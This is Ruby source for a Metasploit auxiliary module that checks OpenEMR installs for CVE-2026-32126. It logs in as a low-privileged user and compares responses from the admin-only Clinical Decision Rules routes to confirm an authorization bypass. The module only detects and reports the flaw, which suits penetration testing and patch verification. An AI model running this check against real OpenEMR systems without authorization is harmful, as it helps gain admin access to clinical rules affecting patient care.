class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0.1 Clinical Decision Rules Authorization Bypass',
        'Description'    => %q{
          Missing authorization (CWE-862) in OpenEMR prior to 8.0.0.1. The ControllerRouter::route()
          method enforces the admin/super ACL only when the CDR controller is 'review' or 'log'
          (shouldSkipAdminAcl). All other controllers (browse, detail, alerts, ajax, edit, add)
          skip the ACL check, allowing any authenticated user to reach admin-only clinical-decision-rules
          routes at interface/super/rules/index.php?action=<controller>!<action>. This enables
          suppression of CDS alerts and modification of clinical plans/rules.

          This module confirms the vulnerability by demonstrating that a low-privileged user
          is denied access to action=review (ACL enforced) but allowed access to action=browse
          (ACL bypassed), proving the inverted-boolean bug.
        },
        'Author'         => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-32126']
        ],
        'DisclosureDate' => 'Mar 11, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  def target_uri_path
    normalize_uri(target_uri.path)
  end

  def perform_login
    # Phase 1: Seed the PHP session via GET to login.php
    print_status('Seeding PHP session...')
    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri_path, 'interface', 'login', 'login.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('Connection failed while seeding session')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received from login page')
      return nil
    end

    vprint_status('Session cookie received')

    # Phase 2: POST login credentials
    print_status("Authenticating as '#{datastore['USERNAME']}'...")
    res = send_request_cgi(
      'method'   => 'POST',
      'uri'      => normalize_uri(target_uri_path, 'interface', 'main', 'main_screen.php'),
      'cookie'   => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => datastore['USERNAME'],
        'clearPass'                    => datastore['PASSWORD'],
        'languageChoice'               => '1'
      }
    )

    unless res
      print_error('Connection failed during login POST')
      return nil
    end

    # Refresh cookies if new ones provided
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    # Check for login failure via redirect to login_screen or error
    location = res.headers['Location'].to_s
    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Login failed - invalid credentials or account locked')
      return nil
    end

    # Phase 3: Two-phase login - must follow token_main redirect to finalize session
    unless location.include?('token_main')
      print_error('Login response missing token_main redirect - authentication failed')
      return nil
    end

    vprint_status('Following token_main redirect to finalize session...')

    # Handle relative vs absolute location
    if location.start_with?('/')
      redirect_uri = location
    else
      redirect_uri = normalize_uri(target_uri_path, location)
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => redirect_uri,
      'cookie' => cookies
    )

    unless res
      print_error('Connection failed following token_main redirect')
      return nil
    end

    # Refresh cookies after redirect (session ID may rotate)
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good('Authentication successful')
    cookies
  end

  def test_cdr_access(cookies, action)
    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri_path, 'interface', 'super', 'rules', 'index.php'),
      'cookie'   => cookies,
      'vars_get' => {
        'action' => action,
        'site'   => datastore['SITE']
      }
    )

    return nil, '' unless res

    [res.code, res.body.to_s]
  end

  def access_denied?(code, body)
    body_lower = body.downcase
    code == 403 ||
      body_lower.include?('access denied') ||
      body_lower.include?('accessdenied') ||
      body_lower.include?('invalid acl') ||
      body_lower.include?('not authorized')
  end

  def access_allowed?(code, body)
    body_lower = body.downcase
    code == 200 &&
      !access_denied?(code, body) &&
      !body_lower.include?('site id is missing') &&
      !body_lower.include?('login_screen.php')
  end

  def run
    # Authenticate to OpenEMR
    cookies = perform_login
    return unless cookies

    # Test action=review (should be DENIED for low-priv - ACL enforced)
    print_status('Testing action=review (ACL should be enforced)...')
    review_code, review_body = test_cdr_access(cookies, 'review')

    if review_code.nil?
      print_error('Connection failed checking action=review')
      return
    end

    review_denied = access_denied?(review_code, review_body)
    vprint_status("action=review returned HTTP #{review_code} (denied=#{review_denied})")

    # Test action=browse (should be ALLOWED for low-priv - ACL bypassed)
    print_status('Testing action=browse (ACL should be bypassed)...')
    browse_code, browse_body = test_cdr_access(cookies, 'browse')

    if browse_code.nil?
      print_error('Connection failed checking action=browse')
      return
    end

    # Check for session issues
    if browse_body.downcase.include?('site id is missing')
      print_error('Site ID missing from session data - authentication issue')
      return
    end

    browse_allowed = access_allowed?(browse_code, browse_body)
    vprint_status("action=browse returned HTTP #{browse_code} (allowed=#{browse_allowed})")

    # Evaluate differential response to confirm vulnerability
    if review_denied && browse_allowed
      print_good('CVE-2026-32126 CONFIRMED - CDR admin ACL bypass (inverted boolean)')
      print_good("Low-priv '#{datastore['USERNAME']}': action=review -> #{review_code} (denied), action=browse -> #{browse_code} (allowed, ACL skipped)")
      print_good('Any authenticated user can access admin-only Clinical Decision Rules controllers')

      report_vuln(
        host:  rhost,
        port:  rport,
        name:  name,
        refs:  references,
        info:  "OpenEMR CDR authorization bypass confirmed. User '#{datastore['USERNAME']}' bypassed admin ACL via action=browse (HTTP #{browse_code}) while action=review was properly denied (HTTP #{review_code})"
      )
    elsif !review_denied && browse_allowed
      print_warning("Unexpected: Both action=review (#{review_code}) and action=browse (#{browse_code}) allowed")
      print_warning('User may have admin/super privileges, or ACL is globally disabled')
    elsif review_denied && !browse_allowed
      print_error("Not vulnerable: Both action=review (#{review_code}) and action=browse (#{browse_code}) denied")
      print_error('Target may be patched (version 8.0.0.1 or later)')
    else
      print_error("Unexpected response: review=#{review_code}, browse=#{browse_code}")
    end
  end
end
